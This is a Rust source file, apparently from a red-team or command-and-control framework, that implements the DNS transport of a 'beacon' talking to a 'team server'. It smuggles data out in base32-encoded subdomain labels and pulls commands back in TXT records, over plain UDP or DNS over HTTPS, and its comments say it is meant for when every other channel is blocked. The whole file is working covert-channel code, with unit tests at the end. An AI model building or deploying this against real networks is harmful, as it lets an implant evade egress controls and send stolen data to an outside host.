//! The DNS transport, plain UDP and as DNS over HTTPS.
//!
//! When every other channel is blocked, the beacon can still talk to the
//! team server through DNS: it asks a resolver for a name that belongs to
//! the tunnel domain and the answer carries the next frame.
//!
//! The wire format is the same on both ends:
//!
//! ```text
//! query   <seq>.<chunk>.<agent>.<domain>
//! answer  TXT records, each one base32 of a slice of the frame
//! ```
//!
//! * `seq`    is the sequence number of the query, eight hex characters.
//! * `chunk`  is the base32 of the bytes the agent sends in this query.
//! * `agent`  is the base32 of the agent id.
//!
//! Both directions are length prefixed: a four byte big endian length in
//! front of every frame, so a chunk that ends in the middle of a frame is
//! reassembled instead of breaking the stream.

use std::io::Write;
use std::net::{SocketAddr, TcpStream, ToSocketAddrs, UdpSocket};
use std::time::Duration;

use crate::transport::Channel;

/// The number of payload bytes in one query label.
pub const CHUNK: usize = 32;

/// The DNS record type of the answers.
const TYPE_TXT: u16 = 16;

/// The DNS class of the answers.
const CLASS_IN: u16 = 1;

/// The label that stands for "no payload".  A DNS label cannot be empty, so
/// the queries that carry nothing need a placeholder.
const EMPTY_LABEL: &str = "-";

/// How many exchanges in a row may fail before a read gives up: a lost
/// answer is ordinary on UDP, a dead resolver is a failed cycle.
const MAX_POLL_FAILURES: u32 = 4;

/// The UDP payload size the query advertises with EDNS: large enough
/// that an answer carries a dozen chunks, small enough that every
/// resolver since the 2019 flag day honours it.  A resolver that
/// truncates anyway answers with TC set, and the poll refuses the
/// answer instead of committing the chunk against half of it.
const EDNS_UDP_SIZE: u16 = 1232;

/// The alphabet of RFC 4648 base32.
const ALPHABET: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZ234567";

/// Where a `doh` channel posts its queries: the resolver endpoint's
/// dialling parts, and the connection kept between polls.
struct DohTarget {
    tls: bool,
    host: String,
    port: u16,
    path: String,
    stream: Option<Box<dyn crate::transport::Stream + Send>>,
}

/// The DNS transport of the beacon.
pub struct DnsChannel {
    resolver: SocketAddr,
    domain: String,
    agent: String,
    /// The bytes that still have to go out.
    out: Vec<u8>,
    /// The bytes that came in and are not a frame yet.
    inbound: Vec<u8>,
    seq: u64,
    timeout: Duration,
    /// The DoH resolver, when this channel posts instead of asking over
    /// UDP.
    doh: Option<DohTarget>,
}

impl DnsChannel {
    /// Create a channel that talks to `resolver` for `domain`.
    pub fn new(resolver: &str, domain: &str, agent_id: &str) -> Result<Self, String> {
        let addr: SocketAddr = resolver
            .to_socket_addrs()
            .map_err(|e| format!("dns: resolve {resolver}: {e}"))?
            .next()
            .ok_or_else(|| format!("dns: {resolver} has no address"))?;
        Ok(DnsChannel {
            resolver: addr,
            domain: domain.trim_end_matches('.').to_ascii_lowercase(),
            agent: base32_encode(agent_id.as_bytes()),
            out: Vec::new(),
            inbound: Vec::new(),
            seq: 0,
            timeout: Duration::from_secs(10),
            doh: None,
        })
    }

    /// Create a channel that posts its queries to a DoH resolver: the
    /// same tunnel wire format, carried as RFC 8484 messages over HTTPS
    /// (or HTTP, when the URL says so).
    pub fn new_doh(doh_url: &str, domain: &str, agent_id: &str) -> Result<Self, String> {
        let target = parse_doh_url(doh_url)?;
        Ok(DnsChannel {
            // Unused on the DoH path; the resolver field predates it.
            resolver: "127.0.0.1:53".parse().unwrap(),
            domain: domain.trim_end_matches('.').to_ascii_lowercase(),
            agent: base32_encode(agent_id.as_bytes()),
            out: Vec::new(),
            inbound: Vec::new(),
            seq: 0,
            timeout: Duration::from_secs(10),
            doh: Some(target),
        })
    }

    /// The name of the next query.
    fn query_name(&self, chunk: &[u8]) -> String {
        let seq = format!("{:08x}", self.seq);
        let payload = if chunk.is_empty() {
            EMPTY_LABEL.to_string()
        } else {
            base32_encode(chunk)
        };
        format!("{}.{}.{}.{}", seq, payload, self.agent, self.domain)
    }

    /// Send one query and read the answer.
    ///
    /// The chunk is only taken out of the buffer (and the sequence
    /// number advanced) once the exchange succeeds: a lost answer
    /// repeats the same query under the same number, and the server
    /// answers a repeat with the bytes it built for it the first time,
    /// if the query did arrive.  Draining here would punch a hole in
    /// the middle of a frame.
    fn poll(&mut self) -> Result<(), String> {
        let take = self.out.len().min(CHUNK);
        let chunk: Vec<u8> = self.out[..take].to_vec();
        let name = self.query_name(&chunk);
        let query = build_query(self.seq as u16, &name);
        let wire = if self.doh.is_some() {
            self.exchange_doh(&query)?
        } else {
            self.exchange_udp(&query)?
        };
        self.accept_answer(take, &wire);
        Ok(())
    }

    /// Commit a successful exchange: the chunk leaves the buffer, the
    /// sequence advances, and whatever the answer carried joins the
    /// inbound stream.
    fn accept_answer(&mut self, take: usize, wire: &[u8]) {
        self.out.drain(..take);
        self.seq = self.seq.wrapping_add(1);
        for text in parse_txt(wire) {
            if let Some(bytes) = base32_decode(&text) {
                self.inbound.extend_from_slice(&bytes);
            }
        }
    }

    /// One query over UDP to the resolver, the classic tunnel shape.
    fn exchange_udp(&self, query: &[u8]) -> Result<Vec<u8>, String> {
        let bind = if self.resolver.is_ipv6() {
            "[::]:0"
        } else {
            "0.0.0.0:0"
        };
        let socket = UdpSocket::bind(bind).map_err(|e| format!("dns: bind: {e}"))?;
        socket
            .set_read_timeout(Some(self.timeout))
            .map_err(|e| format!("dns: timeout: {e}"))?;
        socket
            .send_to(query, self.resolver)
            .map_err(|e| format!("dns: send: {e}"))?;
        let mut buf = vec![0u8; 4096];
        let (n, _) = socket
            .recv_from(&mut buf)
            .map_err(|e| format!("dns: no answer: {e}"))?;
        if n >= 3 && buf[2] & 0x02 != 0 {
            return Err("dns: answer truncated (TC), resolver ignored the EDNS size".to_string());
        }
        Ok(buf[..n].to_vec())
    }

    /// One query posted to the DoH resolver over the kept connection.
    /// A connection the server has closed is dropped and the next poll
    /// dials a fresh one; the retry discipline of the read loop above
    /// absorbs the loss.
    fn exchange_doh(&mut self, query: &[u8]) -> Result<Vec<u8>, String> {
        let timeout = self.timeout;
        let target = self.doh.as_mut().expect("doh channel");
        if target.stream.is_none() {
            target.stream = Some(connect_doh(target, timeout)?);
        }
        let mut stream = target.stream.take().expect("stream checked above");
        let request = format!(
            "POST {} HTTP/1.1\r\nHost: {}\r\nContent-Type: application/dns-message\r\nAccept: application/dns-message\r\nContent-Length: {}\r\n\r\n",
            target.path,
            crate::config::host_port(&target.host, target.port),
            query.len()
        );
        let outcome = stream
            .write_all(request.as_bytes())
            .map_err(|e| format!("doh: send: {e}"))
            .and_then(|()| {
                stream
                    .write_all(query)
                    .map_err(|e| format!("doh: send: {e}"))
            })
            .and_then(|()| stream.flush().map_err(|e| format!("doh: send: {e}")))
            .and_then(|()| {
                super::transport::read_http_response(&mut *stream)
                    .map_err(|e| format!("doh: read: {e}"))
            });
        match outcome {
            Ok((status, body, reusable)) => {
                if status != 200 {
                    return Err(format!("doh: resolver answered {status}"));
                }
                if reusable {
                    if let Some(target) = self.doh.as_mut() {
                        target.stream = Some(stream);
                    }
                }
                Ok(body)
            }
            Err(e) => Err(e),
        }
    }

    /// Take a complete frame out of the reassembly buffer.
    fn take_frame(&mut self) -> Option<Vec<u8>> {
        if self.inbound.len() < 4 {
            return None;
        }
        let size = u32::from_be_bytes([
            self.inbound[0],
            self.inbound[1],
            self.inbound[2],
            self.inbound[3],
        ]) as usize;
        if size == 0 || size > 8 * 1024 * 1024 {
            // The stream is broken: drop it instead of guessing.
            self.inbound.clear();
            return None;
        }
        if self.inbound.len() < 4 + size {
            return None;
        }
        let frame = self.inbound[4..4 + size].to_vec();
        self.inbound.drain(..4 + size);
        Some(frame)
    }
}

impl Channel for DnsChannel {
    fn write_frame(&mut self, frame: &[u8]) -> std::io::Result<()> {
        let len = frame.len() as u32;
        self.out.extend_from_slice(&len.to_be_bytes());
        self.out.extend_from_slice(frame);
        Ok(())
    }

    fn read_frame(&mut self) -> std::io::Result<Vec<u8>> {
        let mut wait = Duration::from_millis(200);
        let mut failures = 0u32;
        loop {
            if let Some(frame) = self.take_frame() {
                return Ok(frame);
            }
            match self.poll() {
                Ok(()) => {
                    failures = 0;
                    if self.take_frame().is_some() {
                        // The answer carried a frame: hand it back on
                        // the next pass without sleeping, and reset
                        // the idle wait.
                        wait = Duration::from_millis(200);
                        continue;
                    }
                }
                Err(err) => {
                    // A lost answer is ordinary on UDP, and the poll
                    // committed nothing, so the same query goes out
                    // again.  A resolver that stays dead fails the
                    // read instead of holding the cycle open.
                    failures += 1;
                    if failures >= MAX_POLL_FAILURES {
                        return Err(std::io::Error::new(std::io::ErrorKind::Other, err));
                    }
                }
            }
            // The tunnel is a poll loop: the answer may carry nothing
            // yet.  The pause grows while it stays empty so an idle
            // wait does not ask five times a second forever, and it
            // resets as soon as bytes arrive.
            std::thread::sleep(wait);
            if wait < Duration::from_secs(1) {
                wait *= 2;
            }
        }
    }

    fn close(&mut self) {
        self.out.clear();
        self.inbound.clear();
    }
}

/// The dialling parts of a DoH resolver URL.
fn parse_doh_url(url: &str) -> Result<DohTarget, String> {
    let (tls, rest) = if let Some(r) = url.strip_prefix("https://") {
        (true, r)
    } else if let Some(r) = url.strip_prefix("http://") {
        (false, r)
    } else {
        return Err(format!(
            "doh: the resolver url must start with http:// or https://: {url}"
        ));
    };
    let (authority, path) = match rest.find('/') {
        Some(i) => (&rest[..i], rest[i..].to_string()),
        None => (rest, "/dns-query".to_string()),
    };
    let (host, port) = match authority.rsplit_once(':') {
        Some((h, p)) if !p.is_empty() && p.chars().all(|c| c.is_ascii_digit()) => (
            h.to_string(),
            p.parse::<u16>()
                .map_err(|_| format!("doh: bad port in {url}"))?,
        ),
        _ => (authority.to_string(), if tls { 443 } else { 80 }),
    };
    if host.is_empty() {
        return Err(format!("doh: the resolver url has no host: {url}"));
    }
    Ok(DohTarget {
        tls,
        host,
        port,
        path,
        stream: None,
    })
}

/// Connect to the DoH resolver, inside TLS when the URL asks for it.
fn connect_doh(
    target: &DohTarget,
    timeout: Duration,
) -> Result<Box<dyn crate::transport::Stream + Send>, String> {
    let addr = (target.host.as_str(), target.port)
        .to_socket_addrs()
        .map_err(|e| format!("doh: resolve {}: {e}", target.host))?
        .next()
        .ok_or_else(|| format!("doh: {} has no address", target.host))?;
    let mut stream = TcpStream::connect_timeout(&addr, Duration::from_secs(15))
        .map_err(|e| format!("doh: connect to {}: {e}", target.host))?;
    let _ = stream.set_read_timeout(Some(timeout));
    let _ = stream.set_write_timeout(Some(timeout));
    if target.tls {
        crate::transport::wrap_tls(stream, &target.host)
            .map_err(|e| format!("doh: tls to {}: {e}", target.host))
    } else {
        Ok(Box::new(stream))
    }
}

/// Build a DNS query for one name.
fn build_query(id: u16, name: &str) -> Vec<u8> {
    let mut out = Vec::with_capacity(64);
    out.extend_from_slice(&id.to_be_bytes());
    // RD=1, one question and one additional: the EDNS OPT at the end.
    out.extend_from_slice(&0x0100u16.to_be_bytes());
    out.extend_from_slice(&1u16.to_be_bytes()); // QDCOUNT
    out.extend_from_slice(&0u16.to_be_bytes()); // ANCOUNT
    out.extend_from_slice(&0u16.to_be_bytes()); // NSCOUNT
    out.extend_from_slice(&1u16.to_be_bytes()); // ARCOUNT
    for label in name.split('.') {
        if label.is_empty() {
            continue;
        }
        let bytes = label.as_bytes();
        let len = bytes.len().min(63);
        out.push(len as u8);
        out.extend_from_slice(&bytes[..len]);
    }
    out.push(0);
    out.extend_from_slice(&TYPE_TXT.to_be_bytes());
    out.extend_from_slice(&CLASS_IN.to_be_bytes());
    // The EDNS OPT record: the root name, type 41, the payload size the
    // resolver may answer with, no options.  Without it the answer is
    // capped at 512 bytes and a frame drains a few chunks per query.
    out.push(0);
    out.extend_from_slice(&41u16.to_be_bytes());
    out.extend_from_slice(&EDNS_UDP_SIZE.to_be_bytes());
    out.extend_from_slice(&0u32.to_be_bytes());
    out.extend_from_slice(&0u16.to_be_bytes());
    out
}

/// Skip a (possibly compressed) name and return the offset behind it.
fn skip_name(data: &[u8], mut offset: usize) -> usize {
    while offset < data.len() {
        let len = data[offset];
        if len == 0 {
            return offset + 1;
        }
        if len & 0xC0 == 0xC0 {
            return offset + 2;
        }
        offset += 1 + len as usize;
    }
    offset
}

/// Read the TXT records of an answer.
fn parse_txt(data: &[u8]) -> Vec<String> {
    let mut out = Vec::new();
    if data.len() < 12 {
        return out;
    }
    let questions = u16::from_be_bytes([data[4], data[5]]) as usize;
    let answers = u16::from_be_bytes([data[6], data[7]]) as usize;
    let mut offset = 12usize;
    for _ in 0..questions {
        offset = skip_name(data, offset);
        offset += 4;
        if offset > data.len() {
            return out;
        }
    }
    for _ in 0..answers {
        offset = skip_name(data, offset);
        if offset + 10 > data.len() {
            break;
        }
        let rtype = u16::from_be_bytes([data[offset], data[offset + 1]]);
        let rdlength = u16::from_be_bytes([data[offset + 8], data[offset + 9]]) as usize;
        offset += 10;
        if offset + rdlength > data.len() {
            break;
        }
        if rtype == TYPE_TXT {
            let rdata = &data[offset..offset + rdlength];
            if !rdata.is_empty() {
                let len = rdata[0] as usize;
                if len + 1 <= rdata.len() {
                    out.push(String::from_utf8_lossy(&rdata[1..1 + len]).to_string());
                }
            }
        }
        offset += rdlength;
    }
    out
}

/// Encode bytes as base32 (RFC 4648, no padding).
fn base32_encode(data: &[u8]) -> String {
    let mut out = String::with_capacity(data.len().div_ceil(5) * 8);
    let mut acc: u32 = 0;
    let mut bits: u32 = 0;
    for &byte in data {
        acc = (acc << 8) | u32::from(byte);
        bits += 8;
        while bits >= 5 {
            let index = ((acc >> (bits - 5)) & 0x1F) as usize;
            out.push(ALPHABET[index] as char);
            bits -= 5;
            acc &= (1 << bits) - 1;
        }
    }
    if bits > 0 {
        let index = ((acc << (5 - bits)) & 0x1F) as usize;
        out.push(ALPHABET[index] as char);
    }
    out
}

/// Decode a base32 string (RFC 4648, padding optional).
fn base32_decode(text: &str) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(text.len() * 5 / 8);
    let mut acc: u32 = 0;
    let mut bits: u32 = 0;
    for ch in text.chars() {
        if ch == '=' {
            continue;
        }
        let upper = ch.to_ascii_uppercase() as u8;
        let value = ALPHABET.iter().position(|c| *c == upper)? as u32;
        acc = (acc << 5) | value;
        bits += 5;
        if bits >= 8 {
            out.push(((acc >> (bits - 8)) & 0xFF) as u8);
            bits -= 8;
            acc &= (1 << bits) - 1;
        }
    }
    Some(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn base32_round_trips() {
        for len in 0..40usize {
            let data: Vec<u8> = (0..len).map(|i| (i * 7 + 3) as u8).collect();
            let text = base32_encode(&data);
            assert!(text.len() <= 63, "a label must stay short: {text}");
            assert_eq!(base32_decode(&text).unwrap(), data);
        }
    }

    #[test]
    fn base32_matches_the_reference_values() {
        assert_eq!(base32_encode(b""), "");
        assert_eq!(base32_encode(b"f"), "MY");
        assert_eq!(base32_encode(b"fo"), "MZXQ");
        assert_eq!(base32_encode(b"foobar"), "MZXW6YTBOI");
    }

    #[test]
    fn the_query_carries_the_name() {
        let query = build_query(1, "00000001.mzxw6ytboi.myagent.umbra.local");
        assert_eq!(&query[0..2], &[0x00, 0x01]);
        assert_eq!(u16::from_be_bytes([query[4], query[5]]), 1);
        assert!(query.windows(4).any(|w| w == b"myag"));
    }

    #[test]
    fn a_frame_is_split_and_reassembled() {
        let mut channel = DnsChannel {
            resolver: "127.0.0.1:53".parse().unwrap(),
            domain: "umbra.local".to_string(),
            agent: base32_encode(b"agent"),
            out: Vec::new(),
            inbound: Vec::new(),
            seq: 0,
            timeout: Duration::from_secs(1),
            doh: None,
        };
        channel.write_frame(b"hello").unwrap();
        assert_eq!(channel.out.len(), 9);
        // The reassembly buffer is empty until the answer arrives.
        assert!(channel.take_frame().is_none());
        channel.inbound.extend_from_slice(&channel.out.clone());
        assert_eq!(channel.take_frame().unwrap(), b"hello".to_vec());
    }
}
